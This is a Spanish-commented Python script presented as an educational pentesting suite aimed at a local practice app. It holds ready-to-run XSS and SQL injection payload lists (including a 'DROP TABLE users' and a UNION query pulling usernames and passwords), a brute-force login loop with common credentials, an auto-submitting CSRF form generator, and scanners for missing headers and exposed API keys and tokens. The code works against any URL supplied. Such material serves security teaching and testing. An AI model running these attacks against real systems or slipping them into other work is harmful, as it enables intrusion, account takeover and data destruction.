"""
Herramientas de Ataque para Pentesting Educativo
USO: Solo en entornos de prueba autorizados
"""

import requests
import json
from urllib.parse import urlencode
import time
from typing import List, Dict

# Configuración
TARGET_BASE_URL = "http://localhost:5000"

class Colors:
    """Colores para salida en terminal"""
    GREEN = '\033[92m'
    RED = '\033[91m'
    YELLOW = '\033[93m'
    BLUE = '\033[94m'
    BOLD = '\033[1m'
    END = '\033[0m'


class XSSAttacker:
    """Herramienta para explotar vulnerabilidades XSS"""
    
    PAYLOADS = [
        "<script>alert('XSS')</script>",
        "<img src=x onerror=alert('XSS')>",
        "<svg onload=alert('XSS')>",
        "'>< script>alert('XSS')</script>",
        "<iframe src=javascript:alert('XSS')></iframe>",
        "<input onfocus=alert('XSS') autofocus>",
        "<marquee onstart=alert('XSS')></marquee>",
        "<body onload=alert('XSS')>",
        "<img src='>alert('XSS')//",
        "<style>@import'javascript:alert(\"XSS\")'</style>",
    ]
    
    def __init__(self, target_url: str = None):
        self.target_url = target_url or f"{TARGET_BASE_URL}/vulnerable/xss-vulnerable"
        self.vulnerable_payloads = []
    
    def test_payload(self, payload: str) -> bool:
        """Prueba si un payload XSS es reflejado en la respuesta"""
        try:
            response = requests.get(
                self.target_url,
                params={'q': payload},
                verify=False,
                timeout=5
            )
            
            # Si el payload aparece sin sanitizar, es vulnerable
            if payload in response.text:
                print(f"{Colors.GREEN}✓ PAYLOAD DÉBIL: {payload[:50]}{Colors.END}")
                return True
            else:
                print(f"{Colors.RED}✗ Payload no reflejado{Colors.END}")
                return False
        except Exception as e:
            print(f"{Colors.RED}✗ Error: {str(e)}{Colors.END}")
            return False
    
    def run_scan(self, verbose: bool = True) -> Dict:
        """Ejecuta un escaneo XSS completo"""
        print(f"\n{Colors.BOLD}=== XSS ATTACK SCAN ==={Colors.END}")
        print(f"Target: {self.target_url}\n")
        
        for payload in self.PAYLOADS:
            if self.test_payload(payload):
                self.vulnerable_payloads.append(payload)
            if verbose:
                time.sleep(0.2)  # Rate limiting simulado
        
        return {
            'vulnerable': len(self.vulnerable_payloads) > 0,
            'payloads_found': len(self.vulnerable_payloads),
            'working_payloads': self.vulnerable_payloads
        }


class SQLInjectionAttacker:
    """Herramienta para explotar vulnerabilidades SQL Injection"""
    
    PAYLOADS = [
        "1' OR '1'='1",
        "1'; DROP TABLE users; --",
        "1' UNION SELECT NULL, username, password FROM users--",
        "' OR 1=1 --",
        "admin' --",
        "1' OR 'a'='a",
        "' OR '1'='1' /*",
        "1' AND '1'='1",
        "1' OR 1=1 --",
        "' UNION ALL SELECT NULL, NULL, NULL --",
    ]
    
    def __init__(self, target_url: str = None):
        self.target_url = target_url or f"{TARGET_BASE_URL}/vulnerable/user-profile"
        self.vulnerable_payloads = []
    
    def test_payload(self, payload: str, param: str = 'id') -> bool:
        """Prueba si un payload SQL Injection es efectivo"""
        try:
            response = requests.get(
                self.target_url,
                params={param: payload},
                verify=False,
                timeout=5
            )
            
            # Buscar evidencia de inyección exitosa
            indicators = [
                'Injected',
                'Hacker',
                'SQL',
                'Error',
                'syntax error'
            ]
            
            for indicator in indicators:
                if indicator.lower() in response.text.lower():
                    print(f"{Colors.GREEN}✓ SQL INJECTION: {payload}{Colors.END}")
                    return True
            
            # Si obtenemos datos inesperados
            if len(response.text) > 500:
                print(f"{Colors.GREEN}✓ RESPUESTA ANORMAL: {payload}{Colors.END}")
                return True
            
            return False
        except Exception as e:
            print(f"{Colors.RED}✗ Error: {str(e)}{Colors.END}")
            return False
    
    def run_scan(self, param: str = 'id', verbose: bool = True) -> Dict:
        """Ejecuta un escaneo SQL Injection completo"""
        print(f"\n{Colors.BOLD}=== SQL INJECTION ATTACK SCAN ==={Colors.END}")
        print(f"Target: {self.target_url}\n")
        
        for payload in self.PAYLOADS:
            if self.test_payload(payload, param):
                self.vulnerable_payloads.append(payload)
            if verbose:
                time.sleep(0.2)
        
        return {
            'vulnerable': len(self.vulnerable_payloads) > 0,
            'payloads_found': len(self.vulnerable_payloads),
            'working_payloads': self.vulnerable_payloads
        }


class BruteForceAttacker:
    """Herramienta para ataque de fuerza bruta contra formularios de login"""
    
    COMMON_PASSWORDS = [
        'password', 'admin123', '123456', 'password123',
        '123456789', 'qwerty', 'abc123', 'letmein',
        'welcome', 'monkey', '1234567', 'dragon'
    ]
    
    COMMON_USERNAMES = [
        'admin', 'root', 'test', 'guest', 'user',
        'administrator', 'superuser', 'testuser'
    ]
    
    def __init__(self, target_url: str = None):
        self.target_url = target_url or f"{TARGET_BASE_URL}/vulnerable/api/login"
        self.successful_credentials = []
    
    def test_credentials(self, username: str, password: str) -> bool:
        """Prueba un conjunto de credenciales"""
        try:
            response = requests.post(
                self.target_url,
                json={'username': username, 'password': password},
                verify=False,
                timeout=5
            )
            
            if response.status_code == 200:
                print(f"{Colors.GREEN}✓ LOGIN EXITOSO: {username}:{password}{Colors.END}")
                return True
            else:
                print(f"{Colors.RED}✗ {username}:{password} - Falló{Colors.END}")
                return False
        except Exception as e:
            print(f"{Colors.RED}✗ Error: {str(e)}{Colors.END}")
            return False
    
    def run_attack(self, usernames: List[str] = None, passwords: List[str] = None, 
                   verbose: bool = True) -> Dict:
        """Ejecuta ataque de fuerza bruta"""
        usernames = usernames or self.COMMON_USERNAMES
        passwords = passwords or self.COMMON_PASSWORDS
        
        print(f"\n{Colors.BOLD}=== BRUTE FORCE ATTACK ==={Colors.END}")
        print(f"Target: {self.target_url}")
        print(f"Usuarios a probar: {len(usernames)}")
        print(f"Contraseñas a probar: {len(passwords)}")
        print(f"Intentos totales: {len(usernames) * len(passwords)}\n")
        
        attempt = 0
        for username in usernames:
            for password in passwords:
                attempt += 1
                print(f"[{attempt}] Probando {username}:{password}...", end='')
                
                if self.test_credentials(username, password):
                    self.successful_credentials.append({
                        'username': username,
                        'password': password
                    })
                
                if verbose:
                    time.sleep(0.3)  # Rate limiting simulado
        
        return {
            'successful': len(self.successful_credentials) > 0,
            'credentials_found': len(self.successful_credentials),
            'working_credentials': self.successful_credentials
        }


class CSRFAttacker:
    """Herramienta para explotar vulnerabilidades CSRF"""
    
    def __init__(self, target_url: str = None):
        self.target_url = target_url or f"{TARGET_BASE_URL}/vulnerable/api/comment"
    
    def generate_csrf_payload(self, action_url: str, form_data: Dict) -> str:
        """Genera HTML con formulario CSRF oculto"""
        form_html = f'''
        <html>
        <body onload="document.forms[0].submit()">
            <form method="POST" action="{action_url}">
        '''
        
        for key, value in form_data.items():
            form_html += f'    <input type="hidden" name="{key}" value="{value}">\n'
        
        form_html += '''
                <input type="submit" value="Click here">
            </form>
            <p>Si ves este mensaje, el atacante pudo ejecutar una acción en tu cuenta.</p>
        </body>
        </html>
        '''
        return form_html
    
    def test_csrf(self, comment: str = "Hacked by CSRF") -> bool:
        """Intenta un POST CSRF simple sin token"""
        try:
            response = requests.post(
                self.target_url,
                data={'comment': comment},
                verify=False,
                timeout=5
            )
            
            if response.status_code == 200 or response.status_code == 201:
                print(f"{Colors.GREEN}✓ CSRF EXITOSO: Comentario publicado sin protección{Colors.END}")
                return True
            else:
                print(f"{Colors.RED}✗ CSRF bloqueado por protección CSRF{Colors.END}")
                return False
        except Exception as e:
            print(f"{Colors.RED}✗ Error: {str(e)}{Colors.END}")
            return False
    
    def run_attack(self, verbose: bool = True) -> Dict:
        """Ejecuta ataque CSRF"""
        print(f"\n{Colors.BOLD}=== CSRF ATTACK ==={Colors.END}")
        print(f"Target: {self.target_url}\n")
        
        is_vulnerable = self.test_csrf()
        
        if is_vulnerable:
            payload = self.generate_csrf_payload(
                self.target_url,
                {'comment': 'Hacked by CSRF Attack!'}
            )
            print(f"\n{Colors.BLUE}Payload HTML generado:{Colors.END}")
            print(payload)
        
        return {
            'vulnerable': is_vulnerable,
            'payload': payload if is_vulnerable else None
        }


class HeaderScanner:
    """Herramienta de escaneo de headers de seguridad faltantes"""
    
    CRITICAL_HEADERS = {
        'Strict-Transport-Security': 'HSTS',
        'X-Content-Type-Options': 'MIME Sniffing Protection',
        'X-Frame-Options': 'Clickjacking Protection',
        'Content-Security-Policy': 'XSS Protection',
        'X-XSS-Protection': 'XSS Filter',
        'Referrer-Policy': 'Information Disclosure'
    }
    
    def __init__(self, target_url: str = None):
        self.target_url = target_url or f"{TARGET_BASE_URL}/vulnerable/missing-headers"
        self.missing_headers = []
        self.present_headers = []
    
    def scan(self) -> Dict:
        """Escanea headers de seguridad"""
        print(f"\n{Colors.BOLD}=== HEADER SECURITY SCAN ==={Colors.END}")
        print(f"Target: {self.target_url}\n")
        
        try:
            response = requests.head(self.target_url, verify=False, timeout=5)
            headers = response.headers
            
            for header, description in self.CRITICAL_HEADERS.items():
                if header in headers:
                    print(f"{Colors.GREEN}✓ {header}: {headers[header][:50]}{Colors.END}")
                    self.present_headers.append(header)
                else:
                    print(f"{Colors.RED}✗ FALTANTE: {header} ({description}){Colors.END}")
                    self.missing_headers.append({'header': header, 'description': description})
            
            # Detectar headers que revelan información
            dangerous_headers = ['Server', 'X-Powered-By', 'X-AspNet-Version']
            print(f"\n{Colors.BOLD}Headers que Revelan Información:{Colors.END}")
            for header in dangerous_headers:
                if header in headers:
                    print(f"{Colors.YELLOW}⚠ {header}: {headers[header]}{Colors.END}")
            
        except Exception as e:
            print(f"{Colors.RED}✗ Error: {str(e)}{Colors.END}")
        
        return {
            'missing_headers': len(self.missing_headers),
            'headers_found': self.missing_headers,
            'score': max(0, 100 - (len(self.missing_headers) * 15))
        }


class InformationDisclosureScanner:
    """Herramienta para detectar información sensible expuesta"""
    
    def __init__(self, target_url: str = None):
        self.target_url = target_url or f"{TARGET_BASE_URL}/vulnerable/exposed-info"
        self.found_secrets = []
    
    def scan(self) -> Dict:
        """Busca información sensible expuesta"""
        print(f"\n{Colors.BOLD}=== INFORMATION DISCLOSURE SCAN ==={Colors.END}")
        print(f"Target: {self.target_url}\n")
        
        try:
            response = requests.get(self.target_url, verify=False, timeout=5)
            
            # Patrones de búsqueda
            patterns = {
                'API_KEY': r'sk_[a-z0-9]{20,}|pk_[a-z0-9]{20,}',
                'AWS': r'AKIA[0-9A-Z]{16}|amzn\.mws\.[0-9a-f]{8}',
                'DATABASE': r'(password|passwd)[\s:=]+[\w\$\-@]+',
                'IP': r'\b(?:192\.168|10\.|172\.1[6-9]|172\.2[0-9]|172\.3[01])\.\d{1,3}\.\d{1,3}\b',
                'GITHUB': r'gh[pousr]{1,3}_[0-9a-zA-Z_]{36,255}',
            }
            
            import re
            for secret_type, pattern in patterns.items():
                matches = re.findall(pattern, response.text, re.IGNORECASE)
                if matches:
                    print(f"{Colors.RED}⚠ {secret_type} ENCONTRADO: {matches[0]}{Colors.END}")
                    self.found_secrets.append({
                        'type': secret_type,
                        'value': matches[0]
                    })
            
            if self.found_secrets:
                print(f"\n{Colors.RED}{Colors.BOLD}!!! INFORMACIÓN SENSIBLE DETECTADA !!!{Colors.END}")
            else:
                print(f"{Colors.GREEN}No se encontró información sensible expuesta{Colors.END}")
        
        except Exception as e:
            print(f"{Colors.RED}✗ Error: {str(e)}{Colors.END}")
        
        return {
            'secrets_found': len(self.found_secrets),
            'vulnerabilities': self.found_secrets
        }


class PenetrationTestSuite:
    """Suite completa de pentesting"""
    
    def __init__(self):
        self.results = {}
    
    def run_all_tests(self, target_base_url: str = TARGET_BASE_URL) -> Dict:
        """Ejecuta todos los tests de seguridad"""
        print(f"\n{Colors.BOLD}{Colors.BLUE}")
        print("╔" + "═" * 60 + "╗")
        print("║" + " " * 15 + "PENETRATION TEST SUITE" + " " * 24 + "║")
        print("╚" + "═" * 60 + "╝")
        print(f"{Colors.END}\n")
        
        # XSS Test
        xss = XSSAttacker(f"{target_base_url}/vulnerable/xss-vulnerable")
        self.results['xss'] = xss.run_scan()
        
        # SQL Injection Test
        sqli = SQLInjectionAttacker(f"{target_base_url}/vulnerable/user-profile")
        self.results['sqli'] = sqli.run_scan()
        
        # Brute Force Test
        bf = BruteForceAttacker(f"{target_base_url}/vulnerable/api/login")
        self.results['brute_force'] = bf.run_attack(verbose=False)
        
        # CSRF Test
        csrf = CSRFAttacker(f"{target_base_url}/vulnerable/api/comment")
        self.results['csrf'] = csrf.run_attack()
        
        # Header Scan
        headers = HeaderScanner(f"{target_base_url}/vulnerable/missing-headers")
        self.results['headers'] = headers.scan()
        
        # Information Disclosure
        info = InformationDisclosureScanner(f"{target_base_url}/vulnerable/exposed-info")
        self.results['info_disclosure'] = info.scan()
        
        self.print_summary()
        return self.results
    
    def print_summary(self):
        """Imprime un resumen de resultados"""
        print(f"\n{Colors.BOLD}{'=' * 60}{Colors.END}")
        print(f"{Colors.BOLD}SUMMARY DE VULNERABILIDADES{Colors.END}")
        print(f"{Colors.BOLD}{'=' * 60}{Colors.END}\n")
        
        vulnerabilities_found = 0
        
        if self.results.get('xss', {}).get('vulnerable'):
            print(f"{Colors.RED}✗ XSS: {self.results['xss']['payloads_found']} payloads exitosos{Colors.END}")
            vulnerabilities_found += 1
        
        if self.results.get('sqli', {}).get('vulnerable'):
            print(f"{Colors.RED}✗ SQL Injection: {self.results['sqli']['payloads_found']} payloads exitosos{Colors.END}")
            vulnerabilities_found += 1
        
        if self.results.get('brute_force', {}).get('successful'):
            print(f"{Colors.RED}✗ Brute Force: {len(self.results['brute_force']['working_credentials'])} credenciales encontradas{Colors.END}")
            vulnerabilities_found += 1
        
        if self.results.get('csrf', {}).get('vulnerable'):
            print(f"{Colors.RED}✗ CSRF: Vulnerable a ataques de falsificación{Colors.END}")
            vulnerabilities_found += 1
        
        if self.results.get('headers', {}).get('missing_headers', 0) > 0:
            print(f"{Colors.RED}✗ Headers: {self.results['headers']['missing_headers']} headers críticos faltantes{Colors.END}")
            vulnerabilities_found += 1
        
        if self.results.get('info_disclosure', {}).get('secrets_found', 0) > 0:
            print(f"{Colors.RED}✗ Info Disclosure: {self.results['info_disclosure']['secrets_found']} secretos expuestos{Colors.END}")
            vulnerabilities_found += 1
        
        print(f"\n{Colors.BOLD}Total de Vulnerabilidades: {vulnerabilities_found}/6{Colors.END}")


if __name__ == '__main__':
    import sys
    
    # Ejecutar suite completa
    suite = PenetrationTestSuite()
    suite.run_all_tests()
